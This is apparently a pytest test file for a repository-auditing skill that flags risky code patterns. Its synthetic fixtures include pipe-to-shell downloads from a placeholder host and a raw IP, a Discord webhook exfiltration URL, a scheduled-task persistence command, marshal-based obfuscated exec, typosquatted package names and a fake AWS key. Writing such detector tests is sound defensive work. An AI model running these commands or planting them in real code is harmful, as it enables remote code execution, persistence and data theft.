"""Phase-2 code signals of the deep audit: one pattern table, host-aware pipe-to-shell, obfuscation, endpoints,
telemetry opt-out, token scope and typosquatting against aibf_rules/popular.txt. Synthetic files only, nothing runs."""
import importlib.util
import json
import sys
from pathlib import Path

import pytest

SCRIPTS = Path(__file__).resolve().parents[1] / "skills" / "ai-influencer-bullshit-firewall" / "scripts"


@pytest.fixture()
def T(tmp_path, monkeypatch):
    monkeypatch.setenv("AIBF_HOME", str(tmp_path / "home"))
    spec = importlib.util.spec_from_file_location("aibf_trace", SCRIPTS / "aibf_trace.py")
    mod = importlib.util.module_from_spec(spec)
    sys.modules["aibf_trace"] = mod
    spec.loader.exec_module(mod)
    return mod


def _ip(*octets):
    # Built at runtime so the privacy scanner does not see literal addresses (RFC 5737 / RFC 1918 samples).
    return ".".join(str(o) for o in octets)


TEST_NET_3 = _ip(203, 0, 113, 7)
TEST_NET_2 = _ip(198, 51, 100, 9)
PRIVATE_LAN = _ip(192, 168, 1, 4)

def repo(tmp_path, files: dict) -> Path:
    root = tmp_path / "r"
    for name, text in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text, encoding="utf-8")
    return root


def test_audit_patterns_are_folded_into_categories(T, tmp_path):
    a = T.deep_audit(repo(tmp_path, {"send.py": "URL = 'https://discord.com/api/webhooks/1/x'\n",
                                     "boot.ps1": "schtasks /create /tn x /tr y\n"}))
    assert "exfiltration" in a["categories"] and "persistence" in a["categories"]
    assert a["code_risk"] > 0


def test_pipe_to_shell_is_host_aware(T, tmp_path):
    a = T.deep_audit(repo(tmp_path, {"a.sh": "curl -fsSL https://sh.rustup.rs | sh\n",
                                     "b.sh": "curl -s https://unknown-tools.example/i.sh | bash\n",
                                     "c.sh": f"wget -qO- http://{TEST_NET_3}/x | sh\n",
                                     "README.md": "curl -fsSL https://bun.sh/install | bash\n"}))
    c = a["categories"]
    assert [x.split(":")[0] for x in c["pipe_to_shell_known_host"]] == ["a.sh"]
    assert [x.split(":")[0] for x in c["pipe_to_shell"]] == ["b.sh"]
    assert [x.split(":")[0] for x in c["pipe_to_shell_raw_ip"]] == ["c.sh"]
    assert not any(k.startswith("pipe_to_shell") and "docs" in k for k in c)
    assert T.CATEGORY_WEIGHT["pipe_to_shell_known_host"] < T.CATEGORY_WEIGHT["pipe_to_shell"] < T.CATEGORY_WEIGHT["pipe_to_shell_raw_ip"]


def test_obfuscation_patterns(T, tmp_path):
    a = T.deep_audit(repo(tmp_path, {"o.py": "import marshal\nexec(marshal.loads(b'...'))\n"}))
    assert "obfuscation" in a["categories"]


def test_endpoints_listed_and_raw_public_ip_flagged(T, tmp_path):
    a = T.deep_audit(repo(tmp_path, {"c.py": f"A = 'https://api.collector-example.io/v1'\nB = 'http://{TEST_NET_2}:8080/x'\n"
                                             f"C = 'http://{PRIVATE_LAN}/'\nD = 'https://github.com/x/y'\n"}))
    hosts = [e.split(" ")[0] for e in a["endpoints"]]
    assert "api.collector-example.io" in hosts and TEST_NET_2 in hosts
    assert PRIVATE_LAN not in hosts and "github.com" not in hosts
    assert "endpoint_raw_ip" in a["categories"]


def test_telemetry_with_and_without_opt_out(T, tmp_path):
    no = T.deep_audit(repo(tmp_path / "1", {"t.js": "import posthog from 'posthog-js'\n"}))
    assert "telemetry_no_opt_out" in no["categories"] and "telemetry_phone_home" not in no["categories"]
    yes = T.deep_audit(repo(tmp_path / "2", {"t.js": "import posthog from 'posthog-js'\nif (process.env.DO_NOT_TRACK) {}\n"}))
    assert "telemetry_with_opt_out" in yes["categories"]
    assert T.CATEGORY_WEIGHT["telemetry_with_opt_out"] < T.CATEGORY_WEIGHT["telemetry_no_opt_out"]


def test_broad_token_scope(T, tmp_path):
    a = T.deep_audit(repo(tmp_path, {"auth.py": "SCOPES = ['repo', 'admin:org', 'delete_repo']\n"}))
    assert "broad_token_scope" in a["categories"]
    ok = T.deep_audit(repo(tmp_path / "ok", {"auth.py": "SCOPES = ['read:user']\n"}))
    assert "broad_token_scope" not in ok["categories"]


def test_typosquatting_uses_popular_txt(T, tmp_path):
    assert "langchain" in T.popular_names()
    a = T.deep_audit(repo(tmp_path, {"requirements.txt": "langchian==0.1\nrequests==2\npreact\n",
                                     "package.json": json.dumps({"name": "x", "dependencies": {"axois": "1"}})}))
    t = " ".join(a["categories"]["typosquatting"])
    assert "langchian" in t and "axois" in t and "'requests'" not in t and "preact" not in t


def test_secrets_are_redacted_in_the_deep_audit(T, tmp_path):
    a = T.deep_audit(repo(tmp_path, {"k.py": "".join(["KEY = 'AKIA", "ABCDEFGHIJKLMNOP'\n"])}))
    hit = a["categories"]["secrets_in_repo"][0]
    assert "[redacted]" in hit and "ABCDEFGHIJKLMNOP" not in hit


def test_code_risk_leaves_trust_signals_out(T, tmp_path):
    a = T.deep_audit(repo(tmp_path, {"a.py": "print(1)\n"}), {"created": "2999-01-01", "license": None, "exists": True})
    assert a["code_risk"] == 0 and a["risk_score"] > 0
